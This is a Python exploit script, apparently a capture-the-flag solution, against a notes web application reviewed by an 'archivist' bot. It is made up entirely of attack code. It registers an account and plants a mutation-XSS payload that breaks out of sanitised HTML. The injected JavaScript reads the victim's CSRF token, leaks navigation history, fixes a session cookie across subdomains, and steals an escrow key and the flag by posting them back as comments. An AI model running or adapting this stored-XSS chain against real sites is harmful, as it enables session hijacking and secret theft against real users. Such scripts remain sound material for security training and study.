#!/usr/bin/env python3
import re
import secrets
import sys
import time

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8090").rstrip("/")
s = requests.Session()


def token(path):
    return re.search(r'name="_csrf" value="([^"]+)"', s.get(BASE + path).text).group(1)


def save(note, body):
    path = f"/notes/{note}" if note else "/notes"
    form = token(f"/notes/{note}/edit" if note else "/notes/new")
    r = s.post(BASE + path, data={"_csrf": form, "title": "Field notes", "tags": "fieldwork", "body": body})
    m = re.search(r"/notes/([a-f0-9]{16})$", r.url)
    if r.status_code != 200 or not m:
        sys.exit("note rejected: " + "; ".join(re.findall(r"<li>(.*?)</li>", r.text)[:4]))
    return m.group(1)


def shape(js, extra=""):
    assert '"' not in js + extra and "&" not in js + extra and "</script" not in js.lower()
    return (
        "<p>Field notes, folio 12.</p>"
        '<select><button><selectedcontent><b><option selected><div><style><option title="</style>'
        "<script>" + js + "</script>"
        "</b></div></option></selectedcontent></button></select>" + extra + '">'
    )


def comment(drop, text_js, extra=""):
    return (
        f"fetch('/api/notes/{drop}/comments',{{method:'POST',{extra}"
        "headers:{'content-type':'application/json','x-csrf-token':t},"
        f"body:JSON.stringify({{text:{text_js}}})}})"
    )


def leaker(drop):
    return (
        "fetch('/desk').then(r=>r.text()).then(x=>{"
        "t=x.match(/csrf-token. content=.(\\w+)/)[1];"
        "navigation.addEventListener('navigate',e=>{if(e.navigationType=='traverse')"
        + comment(drop, "e.destination.url", "keepalive:true,") + "});"
        "navigation.traverseTo(navigation.entries()[1].key)})"
    )


def stealer(drop, shift):
    return (
        "fetch('/desk',{keepalive:true}).then(r=>r.text()).then(x=>{"
        "t=x.match(/csrf-token. content=.(\\w+)/)[1];"
        f"fetch('/api/desk/escrow',{{keepalive:true,headers:{{'x-csrf-token':t,'x-desk-shift':'{shift}'}}}}).then(r=>r.json()).then(j=>"
        + comment(drop, "j.key", "keepalive:true,") + ")})"
    )


def opener(note, sid):
    return (
        "h=location.hostname;"
        "if(h.indexOf('render.')==0){"
        f"document.cookie='psid={sid}; domain='+h.slice(7)+'; path=/notes';"
        f"parent.postMessage({{type:'open',href:'/notes/{note}'}},'*')}}"
    )


user, pw = "scribe_" + secrets.token_hex(4), secrets.token_hex(10)
s.post(BASE + "/register", data={"_csrf": token("/register"), "username": user, "password": pw})
sid = s.cookies.get("psid")

def submit(note):
    for _ in range(40):
        r = s.post(BASE + f"/notes/{note}/submit", data={"_csrf": token(f"/notes/{note}")})
        if "Sent to the archive desk" in r.text:
            return
        time.sleep(2)
    sys.exit("could not submit")


def archivist_comment(note, pattern, seconds):
    for _ in range(seconds // 2):
        time.sleep(2)
        for c in s.get(BASE + f"/api/notes/{note}/comments").json():
            m = re.search(pattern, c["text"]) if c["by"] == "archivist" else None
            if m:
                return m.group(1)
    return None


b = save(None, "<p>Draft.</p>")
save(b, shape(leaker(b)))

a = save(None, "<p>Draft.</p>")
save(a, shape(opener(a, sid), f"<meta http-equiv=refresh content='0;url=/notes/{b}/print'>"))

submit(a)
shift = archivist_comment(b, r"shift=([a-f0-9]{32})", 120)
if not shift:
    sys.exit("no shift ticket after 120 seconds")
print("shift ticket:", shift, file=sys.stderr)

save(b, shape(stealer(b, shift)))
submit(a)
flag = archivist_comment(b, r"(nite\{[^}]*\})", 120)
print(flag) if flag else sys.exit("no flag")
